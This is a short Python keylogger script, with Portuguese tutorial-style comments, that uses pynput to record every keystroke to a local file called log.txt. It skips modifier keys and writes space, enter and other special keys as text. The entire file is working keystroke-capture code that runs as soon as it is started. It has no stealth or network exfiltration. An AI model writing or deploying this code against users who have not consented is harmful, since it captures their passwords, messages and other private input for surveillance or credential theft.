from pynput import keyboard

# Lista de teclas que não queremos registrar (para não poluir o arquivo de log)
IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd
}

def on_press(key):
    # Verifica se a tecla apertada está na lista de ignorar. Se estiver, o script para aqui e não grava nada.
    if key in IGNORAR:
        return

    try:
        # Tenta gravar se for uma tecla "normal" (letra, número, símbolo)
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(key.char)
            
    except AttributeError:
        # Teclas especiais (Enter, Espaço, Backspace) não possuem o atributo '.char', 
        # então o Python dá um "AttributeError". Quando isso acontece, o código cai aqui:
        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ") # Adiciona um espaço real no texto
            elif key == keyboard.Key.enter:
                f.write("\n") # Pula para a linha de baixo
            else:
                # Para outras teclas (como Backspace ou setas), grava o nome dela entre colchetes
                f.write(f" [{key}] ")

# --- INICIALIZADOR DO KEYLOGGER ---
# É essa parte que mantém o script rodando e "ouvindo" tudo o que você digita
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()